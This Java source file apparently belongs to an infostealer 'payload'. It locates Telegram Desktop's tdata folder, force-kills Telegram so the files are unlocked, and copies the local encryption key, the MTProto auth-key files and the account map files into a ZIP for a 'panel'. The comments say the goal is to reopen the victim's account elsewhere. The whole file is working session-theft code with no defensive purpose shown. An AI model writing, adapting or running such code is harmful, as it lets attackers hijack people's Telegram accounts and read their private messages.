package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Pack only Telegram Desktop <b>session / login</b> files from {@code tdata}
 * (not media caches / emoji / user_data).
 *
 * <p>Needed to reopen the account in Telegram Desktop:
 * <ul>
 *   <li>{@code key_datas} — local encryption key</li>
 *   <li>{@code <md5>s} at root — MTProto auth keys (e.g. {@code D877F783D5D3EF8Cs})</li>
 *   <li>{@code <md5>/maps} + {@code configs} — account map pointers</li>
 *   <li>{@code prefix}, {@code usertag}, {@code settingss} — small session meta</li>
 * </ul>
 * ZIP entries are relative to {@code tdata/} → panel path {@code clients/Telegram/tdata/…}.
 */
final class TelegramTdataExport {

    private static final String LOG = "telegram-tdata";

    /** 16 hex chars = TDesktop hashed data-name folder / key file stem. */
    private static final java.util.regex.Pattern HEX16 =
            java.util.regex.Pattern.compile("^[0-9A-Fa-f]{16}$");
    private static final java.util.regex.Pattern HEX16_S =
            java.util.regex.Pattern.compile("^[0-9A-Fa-f]{16}s$");

    private TelegramTdataExport() {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static Path tdataDir() {
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return null;
        }
        return Path.of(appData, "Telegram Desktop", "tdata");
    }

    static boolean exists() {
        Path dir = tdataDir();
        return dir != null && Files.isDirectory(dir) && Files.isRegularFile(dir.resolve("key_datas"));
    }

    /** Kill Telegram Desktop so tdata files are not locked. */
    static void killTelegram() {
        ChromeProcessKill.killProcess("Telegram.exe");
        ChromeProcessKill.killProcess("telegram.exe");
    }

    static boolean wasRunning() {
        return ChromeProcessKill.isRunning("Telegram.exe") || ChromeProcessKill.isRunning("telegram.exe");
    }

    static void restartTelegram() {
        Path exe = telegramExe();
        if (exe != null && ChromeProcessKill.launchDetached(exe)) {
            DevLog.info(LOG, "restarted Telegram → " + exe);
            return;
        }
        if (ChromeProcessKill.launchShell("Telegram.exe")) {
            DevLog.info(LOG, "restarted Telegram via shell");
        } else {
            DevLog.warn(LOG, "Telegram restart failed");
        }
    }

    private static Path telegramExe() {
        String appData = System.getenv("APPDATA");
        if (appData != null && !appData.isBlank()) {
            Path p = Path.of(appData, "Telegram Desktop", "Telegram.exe");
            if (Files.isRegularFile(p)) {
                return p;
            }
        }
        String local = System.getenv("LOCALAPPDATA");
        if (local != null && !local.isBlank()) {
            Path p = Path.of(local, "Telegram Desktop", "Telegram.exe");
            if (Files.isRegularFile(p)) {
                return p;
            }
        }
        return null;
    }

    static ZipResult collect(Path outZip) {
        Path root = tdataDir();
        if (root == null || !Files.isDirectory(root)) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("telegram", "Telegram", false, 0, 0, "", "tdata not found"));
        }
        try {
            List<Path> toPack = listSessionFiles(root);
            if (toPack.isEmpty()) {
                return new ZipResult(
                        false,
                        null,
                        new ClientAppInfo(
                                "telegram",
                                "Telegram",
                                true,
                                0,
                                0,
                                root.toAbsolutePath().toString(),
                                "no session files (key_datas / auth)"));
            }

            Files.createDirectories(outZip.getParent());
            int files = 0;
            long bytes = 0;
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos, 1 << 20);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                // STORED + CRC/size → no data descriptors (panel ZIP merger).
                zos.setMethod(ZipOutputStream.STORED);
                for (Path file : toPack) {
                    if (!Files.isRegularFile(file)) {
                        continue;
                    }
                    String rel = root.relativize(file).toString().replace('\\', '/');
                    if (rel.isBlank() || rel.contains("..")) {
                        continue;
                    }
                    try {
                        long size = Files.size(file);
                        long crc = crc32Of(file);
                        ZipEntry entry = new ZipEntry(rel);
                        entry.setMethod(ZipEntry.STORED);
                        entry.setSize(size);
                        entry.setCompressedSize(size);
                        entry.setCrc(crc);
                        zos.putNextEntry(entry);
                        try (InputStream in = Files.newInputStream(file)) {
                            in.transferTo(zos);
                        }
                        zos.closeEntry();
                        files++;
                        bytes += size;
                    } catch (IOException e) {
                        DevLog.warn(LOG, "skip " + rel + ": " + e.getMessage());
                    }
                }
            }

            if (files == 0) {
                Files.deleteIfExists(outZip);
                return new ZipResult(
                        false,
                        null,
                        new ClientAppInfo(
                                "telegram",
                                "Telegram",
                                true,
                                0,
                                0,
                                root.toAbsolutePath().toString(),
                                "session files locked or empty"));
            }
            DevLog.info(LOG, "session zip " + files + " files (" + bytes + " B) → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "telegram",
                            "Telegram",
                            true,
                            files,
                            bytes,
                            root.toAbsolutePath().toString(),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip failed: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "telegram",
                            "Telegram",
                            true,
                            0,
                            0,
                            root.toAbsolutePath().toString(),
                            e.getMessage() == null ? "zip failed" : e.getMessage()));
        }
    }

    /**
     * Whitelist only login/session artifacts — never emoji, user_data*, dumps, media blobs.
     */
    private static List<Path> listSessionFiles(Path root) throws IOException {
        List<Path> out = new ArrayList<>();

        // Local key + small session meta
        addIfFile(out, root.resolve("key_datas"));
        addIfFile(out, root.resolve("prefix"));
        addIfFile(out, root.resolve("usertag"));
        addIfFile(out, root.resolve("settingss"));
        addIfFile(out, root.resolve("settings"));
        addIfFile(out, root.resolve("working"));

        try (DirectoryStream<Path> ds = Files.newDirectoryStream(root)) {
            for (Path child : ds) {
                String name = child.getFileName().toString();
                if (Files.isRegularFile(child) && HEX16_S.matcher(name).matches()) {
                    // Root auth-key files: D877F783D5D3EF8Cs, A7FDF864FBC10B77s, …
                    out.add(child);
                    continue;
                }
                if (Files.isDirectory(child) && HEX16.matcher(name).matches()) {
                    // Account data folder: only maps + configs (not multi‑MB cache *s blobs)
                    addIfFile(out, child.resolve("maps"));
                    addIfFile(out, child.resolve("configs"));
                }
            }
        }

        return out;
    }

    private static void addIfFile(List<Path> out, Path p) {
        if (Files.isRegularFile(p)) {
            out.add(p);
        }
    }

    private static long crc32Of(Path file) throws IOException {
        CRC32 crc = new CRC32();
        byte[] buf = new byte[1 << 16];
        try (InputStream in = Files.newInputStream(file)) {
            int n;
            while ((n = in.read(buf)) > 0) {
                crc.update(buf, 0, n);
            }
        }
        return crc.getValue();
    }
}
